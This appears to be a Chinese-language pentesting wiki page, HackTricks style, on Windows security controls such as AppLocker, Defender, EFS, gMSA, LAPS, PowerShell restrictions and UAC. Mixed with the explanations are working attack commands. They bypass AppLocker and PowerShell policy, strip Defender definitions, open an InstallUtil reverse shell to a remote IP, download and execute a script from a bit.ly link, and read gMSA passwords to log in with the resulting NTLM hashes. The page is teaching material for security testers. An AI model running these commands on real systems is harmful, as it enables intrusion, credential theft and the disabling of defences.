# <span class="translation-source-anchor" id="windows-security-controls"></span>Windows 安全控制

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="applocker-policy"></span>AppLocker 策略

应用程序白名单是一个已批准的软件应用程序或可执行文件列表，这些程序允许存在并在系统上运行。其目标是保护环境免受有害恶意软件以及不符合组织特定业务需求的未经批准的软件的侵害。

[AppLocker](https://docs.microsoft.com/en-us/windows/security/threat-protection/windows-defender-application-control/applocker/what-is-applocker) 是 Microsoft 的**应用程序白名单解决方案**，并让系统 管理员能够控制**用户可以运行哪些应用程序和文件**。它可以对可执行文件、脚本、Windows 安装程序文件、DLL、打包应用和打包应用安装程序实施**精细控制**。\
组织通常会**阻止 cmd.exe 和 PowerShell.exe**，并限制对某些目录的写入权限，**但这些措施都可以绕过**。

### <span class="translation-source-anchor" id="check"></span>检查

检查哪些文件/扩展名被列入黑名单/白名单：

```bash
Get-ApplockerPolicy -Effective -xml

Get-AppLockerPolicy -Effective | select -ExpandProperty RuleCollections

$a = Get-ApplockerPolicy -effective
$a.rulecollections
```

此注册表路径包含 AppLocker 应用的配置和策略，可用于查看系统当前实施的规则：

- `HKLM\Software\Policies\Microsoft\Windows\SrpV2`

### <span class="translation-source-anchor" id="bypass"></span>绕过

- 可用于绕过 AppLocker 策略的**可写文件夹**：如果 AppLocker 允许在 `C:\Windows\System32` 或 `C:\Windows` 中执行任何内容，则其中存在可供利用的**可写文件夹**来**绕过策略**。

```
C:\Windows\System32\Microsoft\Crypto\RSA\MachineKeys
C:\Windows\System32\spool\drivers\color
C:\Windows\Tasks
C:\windows\tracing
```

- 常见的**受信任** [**“LOLBAS”**](https://lolbas-project.github.io/)二进制文件也可用于绕过 AppLocker。
- **编写不当的规则也可能被绕过**
  - 例如，**`<FilePathCondition Path="%OSDRIVE%*\allowed*"/>`**，你可以在任意位置创建一个名为 **`allowed` 的文件夹**，这样就能获得允许。
  - 组织通常也会专注于**阻止 `%System32%\WindowsPowerShell\v1.0\powershell.exe` 可执行文件**， 但会忽略**其他** [**PowerShell 可执行文件位置**](https://www.powershelladmin.com/wiki/PowerShell_Executables_File_System_Locations)，例如 `%SystemRoot%\SysWOW64\WindowsPowerShell\v1.0\powershell.exe` 或 `PowerShell_ISE.exe`。
- 由于 DLL 强制执行会给系统带来额外负载，而且需要进行大量测试以确保不会造成故障，因此**极少启用 DLL 强制执行**。因此，利用 **DLL 作为后门有助于绕过 AppLocker**。
- 你可以使用 [**ReflectivePick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) 或 [**SharpPick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) 在任何进程中**执行 PowerShell**代码并绕过 AppLocker。更多信息请参阅：[https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode)。<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="credentials-storage"></span>凭据存储

### <span class="translation-source-anchor" id="security-accounts-manager-sam"></span>安全帐户管理器 (SAM)

此文件中存储了本地凭据，密码以哈希形式保存。

### <span class="translation-source-anchor" id="local-security-authority-lsa---lsass"></span>本地安全机构 (LSA) - LSASS

这些**凭据**（已哈希）会**保存在**此子系统的**内存**中，以支持单点登录。\
**LSA**负责管理本地**安全策略**（密码策略、用户权限等）、**身份验证**、**访问令牌**等。\
LSA 会负责检查**提供的凭据**是否存在于**SAM**文件中（用于本地登录），并与**域控制器** **通信**以验证域用户身份。

这些**凭据**会**保存在** **LSASS 进程**中：Kerberos 票证、NT 和 LM 哈希，以及容易解密的密码。

### <span class="translation-source-anchor" id="lsa-secrets"></span>LSA 机密

LSA 可能会在磁盘中保存一些凭据：

- Active Directory 计算机帐户的密码（域控制器不可访问时）。
- Windows 服务帐户的密码
- 计划任务的密码
- 其他（IIS 应用程序的密码等）

### NTDS.dit

这是 Active Directory 的数据库，只存在于域控制器中。

## Defender

[**Microsoft Defender**](https://en.wikipedia.org/wiki/Microsoft_Defender)是一款杀毒软件，适用于 Windows 10、Windows 11 以及多个版本的 Windows Server。它会**阻止** **`WinPEAS`** 等常见的渗透测试工具。不过，有办法可以**绕过这些保护**。

### <span class="translation-source-anchor" id="check-1"></span>检查

要检查 **Defender** 的**状态**，可以执行 PowerShell cmdlet **`Get-MpComputerStatus`**（检查 **`RealTimeProtectionEnabled`** 的值，以确认实时保护是否已启用）：

<pre class="language-powershell"><code class="lang-powershell">PS C:\> Get-MpComputerStatus

[...]
AntispywareEnabled              : True
AntispywareSignatureAge         : 1
AntispywareSignatureLastUpdated : 12/6/2021 10:14:23 AM
AntispywareSignatureVersion     : 1.323.392.0
AntivirusEnabled                : True
[...]
NISEnabled                      : False
NISEngineVersion                : 0.0.0.0
[...]
<strong>RealTimeProtectionEnabled       : True
</strong>RealTimeScanDirection           : 0
PSComputerName                  :
</code></pre>

也可以运行以下命令来枚举相关信息：

```bash
WMIC /Node:localhost /Namespace:\\root\SecurityCenter2 Path AntiVirusProduct Get displayName /Format:List
wmic /namespace:\\root\securitycenter2 path antivirusproduct
sc query windefend

#Delete all rules of Defender (useful for machines without internet access)
"C:\Program Files\Windows Defender\MpCmdRun.exe" -RemoveDefinitions -All
```

## <span class="translation-source-anchor" id="encrypted-file-system-efs"></span>加密文件系统（EFS）

EFS 通过加密来保护文件，使用一种称为**文件加密密钥（FEK）** 的**对称密钥**。此密钥使用用户的**公钥**加密，并存储在加密文件的 $EFS**备用数据流**中。需要解密时，会使用用户数字证书对应的**私钥**，从 $EFS 流中解密 FEK。更多详情请见[此处](https://en.wikipedia.org/wiki/Encrypting_File_System)。

**无需用户主动操作的解密场景**包括：

- 当文件或文件夹被移动到非 EFS 文件系统（如 [FAT32](https://en.wikipedia.org/wiki/File_Allocation_Table)）时，会自动解密。
- 通过 SMB/CIFS 协议在网络上发送的加密文件，会在传输前解密。

这种加密方法使所有者能够**透明地访问**加密文件。不过，仅更改所有者的密码并登录，并不能解密文件。

**要点**：

- EFS 使用对称密钥 FEK，并使用用户的公钥对其加密。
- 解密时使用用户的私钥来访问 FEK。
- 在特定情况下会自动解密，例如复制到 FAT32 或通过网络传输时。
- 所有者无需执行其他操作即可访问加密文件。

### <span class="translation-source-anchor" id="check-efs-info"></span>检查 EFS 信息

检查某个**用户**是否**使用过**此**服务**：查看此路径是否存在：`C:\users\<username>\appdata\roaming\Microsoft\Protect`

使用 cipher /c \<file> 检查**谁**可以**访问**该文件\
也可以在文件夹中使用 `cipher /e` 和 `cipher /d` 来**加密**和**解密**所有文件

### <span class="translation-source-anchor" id="decrypting-efs-files"></span>解密 EFS 文件

#### <span class="translation-source-anchor" id="being-authority-system"></span>以 SYSTEM 权限运行

这种方法要求**受害者用户**在主机内**运行**一个**进程**。如果是这种情况，可以使用 `meterpreter` 会话冒用该用户进程的令牌（使用 `incognito` 中的 `impersonate_token`）。或者你也可以直接`migrate`到该用户的进程。

#### <span class="translation-source-anchor" id="knowing-the-users-password"></span>知道用户密码

Mimikatz 文档介绍了如何导入用户的证书/私钥材料，并在知道密码的情况下解密受 EFS 保护的文件。<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="group-managed-service-accounts-gmsa"></span>组托管服务帐户（gMSA）

Microsoft 开发了**组托管服务帐户（gMSA）**，以简化 IT 基础设施中服务帐户的管理。与通常启用“**密码永不过期**”设置的传统服务帐户不同，gMSA 提供了更安全、更易于管理的解决方案：

- **自动密码管理**：gMSA 使用复杂的 240 个字符密码，并根据域或计算机策略自动更改。此过程由 Microsoft 密钥分发服务（KDC）处理，无需手动更新密码。
- **增强安全性**：这些帐户不会被锁定，也不能用于交互式登录，因此安全性更高。
- **支持多个主机**：gMSA 可在多个主机之间共享，因此非常适合运行于多台服务器上的服务。
- **计划任务功能**：与托管服务帐户不同，gMSA 支持运行计划任务。
- **简化 SPN 管理**：当计算机的 sAMaccount 详细信息或 DNS 名称发生变化时，系统会自动更新服务主体名称（SPN），从而简化 SPN 管理。

gMSA 的密码存储在 LDAP 属性 _**msDS-ManagedPassword**_ 中，并由域控制器（DC）每 30 天自动重置一次。此密码是一个称为 [MSDS-MANAGEDPASSWORD_BLOB](https://docs.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/a9019740-3d73-46ef-a9ae-3ea8eb86ac2e) 的加密数据块， 只有经过授权的管理员和安装了 gMSA 的服务器才能检索该密码，从而确保环境安全。要访问此信息，必须使用 LDAPS 等安全连接，或通过“Sealing & Secure”对连接进行身份验证。

![中继 NTLM 身份验证以获取 gMSA 密码](../../images/asd1.png)<sup>[[1]](#references)</sup>

你可以使用 [**GMSAPasswordReader**](https://github.com/rvazarkar/GMSAPasswordReader)**：**<sup>[[2]](#references)</sup>读取此密码。

```
/GMSAPasswordReader --AccountName jkohler
```

[**在存档的原始研究中了解更多信息**](https://web.archive.org/web/20200724233424/https://cube0x0.github.io/Relaying-for-gMSA/)。<sup>[[1]](#references)</sup>

同一项研究说明了，当被中继的主体获准读取 `msDS-ManagedPassword` 时，如何通过**NTLM 中继攻击**获取**gMSA 密码**。<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="abusing-acl-chaining-to-read-gmsa-managed-password-genericall---readgmsapassword"></span>滥用 ACL 链接读取 gMSA 托管密码（GenericAll -> ReadGMSAPassword）

在许多环境中，低权限用户可以通过滥用配置错误的对象 ACL，在不攻陷 DC 的情况下获取 gMSA 机密：<sup>[[3]](#references)</sup>

- 你可以控制的组（例如，通过 GenericAll/GenericWrite）被授予对某个 gMSA 的 `ReadGMSAPassword` 权限。
- 将自己添加到该组后，你便继承了通过 LDAP 读取 gMSA 的 `msDS-ManagedPassword` 数据块并导出可用 NTLM 凭据的权限。

典型工作流程：

1) 使用 BloodHound 查找路径，并将你已立足的主体标记为 Owned。查找如下关系：
   - GroupA GenericAll -> GroupB；GroupB ReadGMSAPassword -> gMSA

2) 将自己添加到你控制的中间组（以下是使用 bloodyAD 的示例）：

```bash
bloodyAD --host <DC.FQDN> -d <domain> -u <user> -p <pass> add groupMember <GroupWithReadGmsa> <user>
```

3) 通过 LDAP 读取 gMSA 托管密码并导出 NTLM 哈希。NetExec 可自动提取 `msDS-ManagedPassword` 并将其转换为 NTLM：

```bash
# Shows PrincipalsAllowedToReadPassword and computes NTLM automatically
netexec ldap <DC.FQDN> -u <user> -p <pass> --gmsa
# Account: mgtsvc$  NTLM: edac7f05cded0b410232b7466ec47d6f
```

4) 使用 NTLM 哈希进行 gMSA 身份验证（无需明文密码）。如果该帐户属于 Remote Management Users 组，则可以直接使用 WinRM：

```bash
# SMB / WinRM as the gMSA using the NT hash
netexec smb   <DC.FQDN> -u 'mgtsvc$' -H <NTLM>
netexec winrm <DC.FQDN> -u 'mgtsvc$' -H <NTLM>
```

Notes:
- 通过 LDAP 读取 `msDS-ManagedPassword` 需要使用封装（例如 LDAPS/签名+封装）。工具会自动处理。
- gMSA 通常会被授予 WinRM 等本地权限；请确认组成员身份（例如 Remote Management Users），以便规划横向移动。
- 如果你只需要数据块来自行计算 NTLM，请参阅 MSDS-MANAGEDPASSWORD_BLOB 结构。

另一种 ACL 路径是在 gMSA 对象本身上授予写入权限。`msDS-GroupMSAMembership` 是用于确定哪些主体可以检索托管密码的安全描述符。其架构 GUID 为 `888eedd6-ce04-df40-b462-b8a50e41ba38`。对于你所控制的组，如果该属性上存在精确的 `WriteProperty` ACE，则可能有助于更改读取者列表；这与该组已经列入读取者列表并不相同。在认定此路径可用之前，请确认完整的 DACL、拒绝和继承的 ACE，以及有效权限。新增组成员身份后，还需要刷新令牌/会话，才能尝试读取密码。<sup>[[7]](#references)</sup>



## LAPS

**本地管理员密码解决方案 (LAPS)** 可从 [Microsoft](https://www.microsoft.com/en-us/download/details.aspx?id=46899) 下载，用于管理本地管理员密码。这些密码是**随机生成的**、唯一的，并且会**定期更改**，它们集中存储在 Active Directory 中。通过 ACL 将这些密码的访问权限限制为授权用户。授予足够的权限后，即可读取本地管理员密码。


{{#ref}}
../active-directory-methodology/laps.md
{{#endref}}

## <span class="translation-source-anchor" id="ps-constrained-language-mode"></span>PS 受限语言模式

PowerShell [**受限语言模式**](https://devblogs.microsoft.com/powershell/powershell-constrained-language-mode/)会**禁用许多有效使用 PowerShell 所需的功能**，例如阻止使用 COM 对象、仅允许使用经过批准的 .NET 类型、基于 XAML 的工作流、PowerShell 类等。

### <span class="translation-source-anchor" id="check-2"></span>**检查**

```bash
$ExecutionContext.SessionState.LanguageMode
#Values could be: FullLanguage or ConstrainedLanguage
```

### <span class="translation-source-anchor" id="bypass-1"></span>绕过

```bash
#Easy bypass
Powershell -version 2
```

在当前版本的 Windows 上，该绕过方法已不再有效，但你可以使用 [**PSByPassCLM**](https://github.com/padovah4ck/PSByPassCLM)。\
**要编译它，你可能需要** **先** _**添加引用**_ -> _浏览_ -> _浏览_ -> 添加 `C:\Windows\Microsoft.NET\assembly\GAC_MSIL\System.Management.Automation\v4.0_3.0.0.0\31bf3856ad364e35\System.Management.Automation.dll` 并**将项目更改为 .Net4.5**。

#### <span class="translation-source-anchor" id="direct-bypass"></span>直接绕过：

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe /logfile= /LogToConsole=true /U c:\temp\psby.exe
```

#### <span class="translation-source-anchor" id="reverse-shell"></span>反向 Shell：

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe /logfile= /LogToConsole=true /revshell=true /rhost=10.10.13.206 /rport=443 /U c:\temp\psby.exe
```

你可以使用 [**ReflectivePick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) 或 [**SharpPick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick)，在任意进程中**执行 PowerShell** 代码并绕过受限模式。更多信息请参见：[https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode)。<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="ps-execution-policy"></span>PS 执行策略

默认设置为**受限。** 绕过此策略的主要方法：

```bash
1º Just copy and paste inside the interactive PS console
2º Read en Exec
Get-Content .runme.ps1 | PowerShell.exe -noprofile -
3º Read and Exec
Get-Content .runme.ps1 | Invoke-Expression
4º Use other execution policy
PowerShell.exe -ExecutionPolicy Bypass -File .runme.ps1
5º Change users execution policy
Set-Executionpolicy -Scope CurrentUser -ExecutionPolicy UnRestricted
6º Change execution policy for this session
Set-ExecutionPolicy Bypass -Scope Process
7º Download and execute:
powershell -nop -c "iex(New-Object Net.WebClient).DownloadString('http://bit.ly/1kEgbuH')"
8º Use command switch
Powershell -command "Write-Host 'My voice is my passport, verify me.'"
9º Use EncodeCommand
$command = "Write-Host 'My voice is my passport, verify me.'" $bytes = [System.Text.Encoding]::Unicode.GetBytes($command) $encodedCommand = [Convert]::ToBase64String($bytes) powershell.exe -EncodedCommand $encodedCommand
```

更多内容请见[此处](https://blog.netspi.com/15-ways-to-bypass-the-powershell-execution-policy/)<sup>[[5]](#references)</sup>

## <span class="translation-source-anchor" id="security-support-provider-interface-sspi"></span>安全支持提供程序接口 (SSPI)

这是可用于对用户进行身份验证的 API。

SSPI 会为两台通信中的计算机选择适当的身份验证协议；若 Kerberos 可用，则优先使用它。这些协议由安全支持提供程序 (SSP) 实现，并以 DLL 的形式安装在 Windows 上；通信双方都必须支持协商选定的提供程序。

### <span class="translation-source-anchor" id="main-ssps"></span>主要 SSP

- **Kerberos**：首选协议
  - %windir%\Windows\System32\kerberos.dll
- **NTLMv1** 和 **NTLMv2**：用于兼容性
  - %windir%\Windows\System32\msv1_0.dll
- **Digest**：用于 Web 服务器和 LDAP，密码以 MD5 哈希形式表示
  - %windir%\Windows\System32\Wdigest.dll
- **Schannel**：SSL 和 TLS
  - %windir%\Windows\System32\Schannel.dll
- **Negotiate**：用于协商要使用的协议（Kerberos 或 NTLM；默认使用 Kerberos）
  - %windir%\Windows\System32\lsasrv.dll

#### <span class="translation-source-anchor" id="the-negotiation-could-offer-several-methods-or-only-one"></span>协商时可以提供多种方法，也可以只提供一种。

<a id="uac"></a>

## <span class="translation-source-anchor" id="uac---user-account-control"></span>UAC - 用户帐户控制

[用户帐户控制 (UAC)](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/how-user-account-control-works) 是一项功能，可在执行**需要提升权限的操作时提示用户确认**。


{{#ref}}
uac-user-account-control.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [gMSA 中继攻击 – cube0x0（互联网档案馆）](https://web.archive.org/web/20200724233424/https://cube0x0.github.io/Relaying-for-gMSA/)
- [2] [GMSAPasswordReader](https://github.com/rvazarkar/GMSAPasswordReader)
- [3] [HTB Sendai – 0xdf：通过权限链式利用 gMSA 访问 WinRM](https://0xdf.gitlab.io/2025/08/28/htb-sendai.html)
- [4] [darthsidious – 绕过 AppLocker 和 PowerShell 受限语言模式](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode)
- [5] [NetSPI – 绕过 PowerShell 执行策略的 15 种方法](https://blog.netspi.com/15-ways-to-bypass-the-powershell-execution-policy/)
- [6] [howto ~ 解密 EFS 文件](https://github.com/gentilkiwi/mimikatz/wiki/howto-~-decrypt-EFS-files)
- [7] [Microsoft - ms-DS-GroupMSAMembership 属性](https://learn.microsoft.com/en-us/windows/win32/adschema/a-msds-groupmsamembership)

{{#include ../../banners/hacktricks-training.md}}
